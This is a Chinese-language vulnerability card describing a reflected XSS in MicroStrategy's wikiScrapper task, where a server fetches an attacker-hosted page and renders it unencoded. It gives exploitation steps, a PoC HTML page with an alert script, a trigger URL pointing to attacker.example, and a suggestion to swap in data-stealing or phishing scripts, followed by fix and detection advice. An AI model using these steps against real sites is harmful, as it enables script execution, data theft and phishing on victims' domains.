---
id: web-generic-xss-wikiscrapper-url-fetch-render-reflected
title: MicroStrategy wikiScrapper 任务按 searchString 抓取外部网页并原样渲染：攻击者托管含 wikitable 的恶意页面触发目标域反射型 XSS
type: scenario
domain: web
path: web/generic/xss
technique: url-fetch-and-render-reflected-xss
tags:
- xss
- reflected-xss
- ssrf
- content-aggregation
- microstrategy
- output-encoding
- bug-bounty
cve: []
severity: medium
confidence: high
status: verified
created: '2026-11-22'
updated: '2026-11-22'
verification:
  verified_by: verifier-V1003
  verified_at: '2026-11-22T02:22:23+08:00'
  notes: 已对照原文与img12/13/14/15核对；searchString以http或https开头时服务端Jsoup抓取外部页面、要求HTML/Body/H1标记与含wikitable类的table、抓回内容未编码直接渲染导致m-nexus.thefacebook.com域弹框，均与原文一致；15张图抽读01/03/04/05/09/11/12/13/14/15十张关键图，其余按图片预算策略性未读；原文未给组件版本，未填affected_versions正确；dedup首条为自身自匹配，与同SDK uploadFile卡内容来源不同，属独立链；卡片无sources/URL/作者/文章ID；未实际执行PoC
url: /docs/web/generic/xss/web-generic-xss-wikiscrapper-url-fetch-render-reflected/
draft: false
kb_aliases:
- 抓取型反射 XSS
- wikiScrapper XSS
- searchString XSS
- 服务端抓取 HTML 未编码渲染
- 内容聚合器 XSS
---

## 一句话结论

MicroStrategy Web SDK 的 `wikiScrapper` 任务把 `searchString` 参数当关键字/URL 处理：当它以 `http://`/`https://` 开头时服务端会抓取该 URL 的内容，并在响应中**未做输出编码直接渲染**；攻击者在自有站点托管满足解析条件（含 `<html>/<body>/<h1>` 且存在 `class` 含 `wikitable` 的表格）的页面并嵌入 XSS payload，再把该 URL 传入 `searchString`，受害者打开构造链接即在目标域（原文 `m-nexus.thefacebook.com`）触发反射型 XSS。

## 原理

- **抓取能力**：`wikiScrapper` 任务设计用于按关键字抓取 Wikipedia 数据；`searchString` 若以 `http://`/`https://` 开头，则服务端将其当作目标 URL 抓取内容（等于一个受限的 SSRF/内容聚合器）。
- **渲染未编码**：抓回的网页内容被直接拼接进任务响应 HTML，没有 HTML 实体编码或剥离标签，页面内的 `<script>`/事件属性随响应在目标源执行。
- **解析前置条件**：抓取端对页面结构有要求——必须有 `HTML`、`Body`、`H1` 标记，且页面中至少有一个 `class` 包含 `wikitable` 的 `<table>`；不满足时抓取/解析失败或不渲染。攻击者可按条件构造页面通过校验。
- **为什么是反射型**：payload 不在目标站存储，存在于攻击者提供的 URL 内容中，受害者访问一次构造链接触发一次；但响应在目标域渲染，脚本以目标源身份执行，可读取目标域数据或发起同源操作。
- 与普通反射型 XSS 的区别：注入点不是请求参数本身，而是「参数指定的第三方页面内容」，属于参数→SSRF→渲染 sink 的组合；防御方只看参数值可能认为它只是 URL。

## 触发条件

- 目标暴露 MicroStrategy Web SDK 的 `wikiScrapper`（或类似的 URL 抓取渲染任务）且未鉴权。
- 目标服务器可出网访问攻击者托管的页面。
- 攻击者页面满足抓取端的结构要求（HTML/Body/H1、wikitable 表格）。
- 受害者浏览器访问构造链接，目标站点无 CSP 阻止内联脚本。

## 利用步骤

1. 枚举任务发现 `wikiScrapper`，确认 `searchString` 参数行为（关键字 vs URL）。
2. 在可匿名托管 HTML 的站点（原文用 htmlpasta）放置满足结构的恶意页面，payload 放在表格单元格或正文中。
3. 构造链接：`https://target/.../wikiScrapper?searchString=https://attacker/page.html`。
4. 受害者（或自己先验证）打开链接；服务端抓取攻击者页面并渲染，`alert(document.domain)` 在目标域弹出。
5. 替换 payload 为读取目标域数据、发起同源请求或钓鱼表单的脚本。

## PoC

攻击者托管的页面（满足 HTML/Body/H1 + wikitable 条件）：

```html
<html>
<body>
<h1>wiki</h1>
<table class="wikitable">
  <tr><td><script>alert(document.domain)</script></td></tr>
</table>
</body>
</html>
```

触发链接：

```text
https://target.example/WebTasks/wikiScrapper?searchString=https://attacker.example/page.html
```

目标服务端抓取 page.html 并将内容渲染进响应，脚本在 `target.example` 源下执行（原文截图 14/15 为弹框）。

## 变体与关联

- **同模式复用**：任何「按 URL 抓取第三方内容后拼接渲染」的功能（RSS/收藏/预览/翻译/网页抓取器）都可能存在同类抓取型反射 XSS；判断点是服务端是否把抓回内容当 HTML 输出。
- **结构条件绕过**：若抓取端要求特定标记，按需补齐（如 wikitable 表格、H1）；也可尝试在表格属性/单元格中注入事件属性绕过简单过滤。
- **与 SSRF 的关系**：同一抓取能力可先用于 SSRF 探测内网（见 [[web-generic-ssrf-avatar-urlopen-internal-service]] 的同类 URL 抓取面），本卡利用的是渲染侧 XSS。
- 与 [[web-generic-xss-microstrategy-uploadfile-task-content-xss]] 同属该 SDK 任务端点未编码渲染，但内容来源（抓取 URL vs 上传文件回显）不同。

## 检测与防御

- 修复：抓取内容一律按纯文本处理并 HTML 实体编码，或只提取白名单字段（如标题文本）渲染，禁止整体 HTML 拼接。
- 加固：`searchString` 仅允许关键字或白名单域名（如 wikipedia.org）；任务端点加认证；CSP 禁止内联脚本；限制服务端出网。
- 检测：任务请求参数中出现外部 URL、响应中出现外部页面 HTML/脚本；异常抓取行为与出站请求日志。
